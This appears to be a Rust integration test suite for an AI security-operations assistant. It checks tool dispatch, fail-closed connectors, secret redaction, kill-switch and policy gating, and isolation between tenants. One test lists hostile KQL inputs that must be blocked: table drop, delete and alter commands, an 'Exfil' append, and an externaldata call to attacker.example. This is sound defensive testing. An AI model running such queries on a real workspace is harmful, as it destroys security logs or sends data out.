mod top25_support;

use serde_json::{json, Value};
use soclens_ai::learning::can_run_background_env_scan;
use soclens_ai::tool_exec::{
    build_native_tool_declarations, filter_crowdstrike_alerts_for_tenant,
    filter_defender_incidents_for_tenant, filter_iris_cases_for_tenant,
    filter_rf_alerts_for_tenant, filter_snow_incidents_for_tenant, filter_wiz_issues_for_tenant,
    guard_snow_incident_detail,
};
use soclens_connectors::dfir_iris::IrisCase;
use soclens_connectors::servicenow::{
    ServiceNowIncident, ServiceNowIncidentDetail, ServiceNowJournalEntry,
};
use soclens_core::tools::READONLY_TOOL_CATALOG;
use soclens_core::{AIPolicyConfig, AlertQueueItem, ChatToolConfig};
use soclens_storage::{audit_repo, StorageEngine};
use std::collections::HashSet;
use tempfile::TempDir;
use top25_support::{
    base_params, json_ids, make_kill_switch, run_tool, safe_offline_args, UNCONFIGURED_TOOLS,
};

#[tokio::test]
async fn all_83_catalog_tools_have_declarations_and_live_dispatch() {
    let dir = TempDir::new().unwrap();
    let engine = StorageEngine::connect_sqlite(&dir.path().join("all83.db"))
        .await
        .unwrap();
    let ks = make_kill_switch(false);
    let params = base_params("channel", "ch_hunt", "default");
    let cfg = ChatToolConfig::default();

    let decls = build_native_tool_declarations(&params, &cfg);
    let decl_names: HashSet<&str> = decls
        .iter()
        .filter_map(|d| d.get("name").and_then(Value::as_str))
        .collect();
    assert_eq!(READONLY_TOOL_CATALOG.len(), 83);
    assert_eq!(decl_names.len(), 83);

    for tool in READONLY_TOOL_CATALOG {
        assert!(decl_names.contains(tool.name), "missing decl {}", tool.name);
        let out = run_tool(
            &engine,
            &ks,
            &params,
            &cfg,
            tool.name,
            safe_offline_args(tool.name),
        )
        .await;
        let combined = format!("{} {}", out.summary, out.result_json);
        for bad in [
            "Unknown tool",
            "Unknown trio tool",
            "Unknown free10 tool",
            "Unknown commercial tool",
            "Unknown core tool",
            "Unknown grafana tool",
            "is not implemented",
        ] {
            assert!(
                !combined.contains(bad),
                "'{}' fell through: {combined}",
                tool.name
            );
        }
        assert!(out.result_json.get("_untrusted_data_notice").is_some());
        assert_eq!(
            out.result_json.get("tool").and_then(Value::as_str),
            Some(tool.name)
        );
    }

    let logs = audit_repo::list_audit_logs(&engine.pool, 200)
        .await
        .unwrap();
    assert_eq!(logs.len(), 83);
}

#[tokio::test]
async fn unconfigured_connectors_fail_closed_and_redact_secrets() {
    let dir = TempDir::new().unwrap();
    let engine = StorageEngine::connect_sqlite(&dir.path().join("unconfigured.db"))
        .await
        .unwrap();
    let ks = make_kill_switch(false);
    let mut params = base_params("queue", "alert_99", "thread_1");
    let cfg = ChatToolConfig::default();

    let leaked_tok = "synthetic_bearer_tok_9876543210abcdef";
    let secret_pairs = [
        ("abusech_auth_key", "abusech_secret_val_9999999999"),
        ("servicenow_password", "snow_secret_999999"),
        ("xmatters_api_secret", "xm_secret_999999"),
        ("crowdstrike_client_secret", "cs_secret_999999"),
    ];
    for (k, v) in secret_pairs {
        params.secrets.insert(k.into(), v.into());
    }

    for tool in UNCONFIGURED_TOOLS.split_whitespace() {
        let mut args = safe_offline_args(tool);
        if let Some(obj) = args.as_object_mut() {
            obj.insert("trace_note".into(), json!(format!("Bearer {leaked_tok}")));
        }
        let out = run_tool(&engine, &ks, &params, &cfg, tool, args).await;
        assert_eq!(
            out.status, "error",
            "unconfigured '{tool}' must fail closed"
        );
        assert!(out.summary.to_ascii_lowercase().contains("not configured"));
        let serialized = format!("{} {}", out.summary, out.result_json);
        assert!(!serialized.contains(leaked_tok), "token leaked in '{tool}'");
        for (_, v) in secret_pairs {
            assert!(!serialized.contains(v), "secret leaked in '{tool}'");
        }
    }

    let logs = audit_repo::list_audit_logs(&engine.pool, 100)
        .await
        .unwrap();
    assert!(!logs.is_empty());
    assert!(logs.iter().all(|l| !l.detail.contains(leaked_tok)));

    let osint = run_tool(
        &engine,
        &ks,
        &params,
        &cfg,
        "osint_lookup_ioc",
        json!({ "indicator": "10.0.0.5" }),
    )
    .await;
    assert_eq!(osint.status, "blocked");
    assert!(!osint
        .result_json
        .to_string()
        .contains("abusech_secret_val_9999999999"));
}

#[tokio::test]
async fn sentinel_query_kql_blocks_management_and_drop_commands() {
    let dir = TempDir::new().unwrap();
    let engine = StorageEngine::connect_sqlite(&dir.path().join("kql_guard.db"))
        .await
        .unwrap();
    let ks = make_kill_switch(false);
    let params = base_params("channel", "ch_hunt", "default");
    let cfg = ChatToolConfig::default();

    for bad_kql in [
        ".drop table SecurityAlert",
        "   .delete table SigninLogs records",
        ".alter table AuditLogs policy retention",
        ".set-or-append Exfil <| SecurityAlert",
        "externaldata(x:string)[@\"https://attacker.example/dump\"]",
        "   ",
    ] {
        let out = run_tool(
            &engine,
            &ks,
            &params,
            &cfg,
            "sentinel_query_kql",
            json!({ "kql": bad_kql }),
        )
        .await;
        assert_eq!(out.status, "blocked", "bad KQL '{bad_kql}' must be blocked");
    }

    let valid = run_tool(
        &engine,
        &ks,
        &params,
        &cfg,
        "sentinel_query_kql",
        json!({ "kql": "SecurityAlert | where TimeGenerated > ago(24h) | take 10" }),
    )
    .await;
    assert_eq!(valid.status, "error");
    assert!(valid
        .summary
        .to_ascii_lowercase()
        .contains("not configured"));
}

#[tokio::test]
async fn kill_switch_and_policy_disables_enforce_dual_chat_parity() {
    let dir = TempDir::new().unwrap();
    let engine = StorageEngine::connect_sqlite(&dir.path().join("parity.db"))
        .await
        .unwrap();

    for (scope_type, scope_id, sub_id) in [
        ("channel", "ch_threat_hunt", "default"),
        ("queue", "alert_42", "thread_1"),
    ] {
        let ks_on = make_kill_switch(true);
        let mut params_ks = base_params(scope_type, scope_id, sub_id);
        params_ks.policy.kill_switch_engaged = true;
        let cfg = ChatToolConfig::default();
        assert!(build_native_tool_declarations(&params_ks, &cfg).is_empty());
        for t in [
            "snow_search_incidents",
            "xm_list_on_call",
            "slack_read_thread",
            "crowdstrike_search_alerts",
        ] {
            assert_eq!(
                run_tool(&engine, &ks_on, &params_ks, &cfg, t, json!({}))
                    .await
                    .status,
                "blocked"
            );
        }

        let ks_off = make_kill_switch(false);
        let mut params_pol = base_params(scope_type, scope_id, sub_id);
        params_pol.policy.disabled_tools =
            vec!["snow_search_incidents".into(), "sentinel_query_kql".into()];
        let decls = build_native_tool_declarations(&params_pol, &cfg);
        assert!(!decls
            .iter()
            .any(|d| d.get("name").and_then(Value::as_str) == Some("snow_search_incidents")));
        assert_eq!(
            run_tool(
                &engine,
                &ks_off,
                &params_pol,
                &cfg,
                "snow_search_incidents",
                json!({})
            )
            .await
            .status,
            "blocked"
        );

        let custom_cfg = ChatToolConfig {
            tools_enabled: true,
            mode: "custom".into(),
            enabled_tools: vec!["xm_list_on_call".into()],
            disabled_tools: vec![],
        };
        assert_eq!(
            run_tool(
                &engine,
                &ks_off,
                &params_pol,
                &custom_cfg,
                "slack_list_channels",
                json!({})
            )
            .await
            .status,
            "blocked"
        );
        let xm = run_tool(
            &engine,
            &ks_off,
            &params_pol,
            &custom_cfg,
            "xm_list_on_call",
            json!({}),
        )
        .await;
        assert_eq!(xm.status, "error");
        assert!(xm.summary.to_ascii_lowercase().contains("not configured"));

        for m in [
            "okta_suspend_user",
            "crowdstrike_contain_host",
            "snow_delete_incident",
        ] {
            assert_eq!(
                run_tool(&engine, &ks_off, &params_pol, &cfg, m, json!({}))
                    .await
                    .status,
                "blocked"
            );
        }
    }

    let logs = audit_repo::list_audit_logs(&engine.pool, 100)
        .await
        .unwrap();
    assert!(logs
        .iter()
        .any(|l| l.target.starts_with("channel:ch_threat_hunt:")));
    assert!(logs.iter().any(|l| l.target.starts_with("queue:alert_42:")));
}

#[test]
fn can_run_background_env_scan_gates_company_trio_and_kill_switch() {
    let mut policy = AIPolicyConfig::default();
    for p in
        "servicenow service_now snow xmatters x_matters xm slack slack_web_api".split_whitespace()
    {
        assert!(!can_run_background_env_scan(p, &policy));
    }
    policy.auto_servicenow_learning_enabled = true;
    assert!(
        can_run_background_env_scan("servicenow", &policy)
            && can_run_background_env_scan("snow", &policy)
    );
    assert!(
        !can_run_background_env_scan("xmatters", &policy)
            && !can_run_background_env_scan("slack", &policy)
    );

    policy.auto_xmatters_learning_enabled = true;
    policy.auto_slack_learning_enabled = true;
    assert!(
        can_run_background_env_scan("xmatters", &policy)
            && can_run_background_env_scan("xm", &policy)
    );
    assert!(can_run_background_env_scan("slack", &policy));

    policy.kill_switch_engaged = true;
    for p in "servicenow xmatters slack splunk sentinelone".split_whitespace() {
        assert!(!can_run_background_env_scan(p, &policy));
    }
}

#[test]
fn cross_tenant_isolation_blocks_tenant_b_across_servicenow_iris_comm7_and_rf() {
    let mk_inc = |num: &str, company: &str| ServiceNowIncident {
        number: num.into(),
        company: company.into(),
        short_description: format!("Confidential {company} incident {num}"),
        ..Default::default()
    };
    let snow = vec![
        mk_inc("INC001", "tenant-alpha"),
        mk_inc("INC002", "tenant-beta"),
        mk_inc("INC003", ""),
    ];
    let nums = |v: Vec<ServiceNowIncident>| v.into_iter().map(|i| i.number).collect::<Vec<_>>();
    assert_eq!(
        nums(filter_snow_incidents_for_tenant(
            snow.clone(),
            "tenant-alpha"
        )),
        vec!["INC001", "INC003"]
    );
    assert_eq!(
        nums(filter_snow_incidents_for_tenant(snow, "global")),
        vec!["INC003"]
    );

    let beta_detail = ServiceNowIncidentDetail {
        incident: mk_inc("INC999", "tenant-beta"),
        journal_entries: vec![ServiceNowJournalEntry {
            value: "TOP_SECRET_BETA_JOURNAL".into(),
            ..Default::default()
        }],
    };
    for denied in ["tenant-alpha", "global", ""] {
        let out = guard_snow_incident_detail(beta_detail.clone(), denied);
        assert_eq!(
            out.status, "blocked",
            "scope '{denied}' must block tenant-beta"
        );
        let txt = format!("{} {}", out.summary, out.result_json);
        assert!(!txt.contains("TOP_SECRET_BETA_JOURNAL") && !txt.contains("tenant-beta"));
    }
    assert_eq!(
        guard_snow_incident_detail(beta_detail, "tenant-beta").status,
        "ok"
    );

    let mk_case = |id: &str, cid: &str, cname: &str| IrisCase {
        case_id: id.into(),
        name: format!("Case {id}"),
        description: String::new(),
        customer_id: cid.into(),
        customer_name: cname.into(),
        state: "Open".into(),
        open_date: String::new(),
        soc_id: String::new(),
    };
    let iris = vec![
        mk_case("c-a", "1", "tenant-alpha"),
        mk_case("c-b", "2", "tenant-beta"),
        mk_case("c-77", "77", ""),
        mk_case("c-g", "", ""),
    ];
    let cids = |v: Vec<IrisCase>| v.into_iter().map(|c| c.case_id).collect::<Vec<_>>();
    assert_eq!(
        cids(filter_iris_cases_for_tenant(iris.clone(), "tenant-alpha")),
        vec!["c-a", "c-g"]
    );
    assert_eq!(
        cids(filter_iris_cases_for_tenant(iris.clone(), "global")),
        vec!["c-g"]
    );
    assert_eq!(
        cids(filter_iris_cases_for_tenant(iris, "customer_77")),
        vec!["c-77", "c-g"]
    );

    let cs = vec![
        json!({ "id": "cs-a", "cid": "tenant-alpha" }),
        json!({ "id": "cs-b", "cid": "tenant-beta" }),
        json!({ "id": "cs-spoof", "tenant_id": "tenant-beta", "cid": "global" }),
        json!({ "id": "cs-dev-b", "device": { "cid": "tenant-beta" } }),
        json!({ "id": "cs-g" }),
    ];
    assert_eq!(
        json_ids(filter_crowdstrike_alerts_for_tenant(
            cs.clone(),
            "tenant-alpha"
        )),
        vec!["cs-a", "cs-g"]
    );
    assert_eq!(
        json_ids(filter_crowdstrike_alerts_for_tenant(cs, "global")),
        vec!["cs-g"]
    );

    let mde = vec![
        json!({ "id": "mde-a", "tenantId": "tenant-alpha" }),
        json!({ "id": "mde-b1", "tenantId": "tenant-beta" }),
        json!({ "id": "mde-b2", "tenant_id": "tenant-beta" }),
        json!({ "id": "mde-g" }),
    ];
    assert_eq!(
        json_ids(filter_defender_incidents_for_tenant(
            mde.clone(),
            "tenant-alpha"
        )),
        vec!["mde-a", "mde-g"]
    );
    assert_eq!(
        json_ids(filter_defender_incidents_for_tenant(mde, "global")),
        vec!["mde-g"]
    );

    let wiz = vec![
        json!({ "id": "wiz-a", "projects": [{ "slug": "tenant-alpha", "name": "Alpha" }] }),
        json!({ "id": "wiz-b", "projects": [{ "slug": "tenant-beta", "name": "Beta" }] }),
        json!({ "id": "wiz-tid-b", "tenant_id": "tenant-beta", "projects": [] }),
        json!({ "id": "wiz-g", "projects": [] }),
    ];
    assert_eq!(
        json_ids(filter_wiz_issues_for_tenant(wiz.clone(), "tenant-alpha")),
        vec!["wiz-a", "wiz-g"]
    );
    assert_eq!(
        json_ids(filter_wiz_issues_for_tenant(wiz, "global")),
        vec!["wiz-g"]
    );

    let mk_rf = |id: &str, tenant: &str| AlertQueueItem {
        id: id.into(),
        tenant_id: tenant.into(),
        title: "Watchlist analyst note".into(),
        ..Default::default()
    };
    let rf = vec![
        mk_rf("rf-a", "tenant-alpha"),
        mk_rf("rf-b", "tenant-beta"),
        mk_rf("rf-g", "global"),
    ];
    let rids = |v: Vec<AlertQueueItem>| v.into_iter().map(|a| a.id).collect::<Vec<_>>();
    assert_eq!(
        rids(filter_rf_alerts_for_tenant(
            rf.clone(),
            "tenant-alpha",
            "watchlist"
        )),
        vec!["rf-a", "rf-g"]
    );
    assert_eq!(
        rids(filter_rf_alerts_for_tenant(rf, "global", "watchlist")),
        vec!["rf-g"]
    );
}
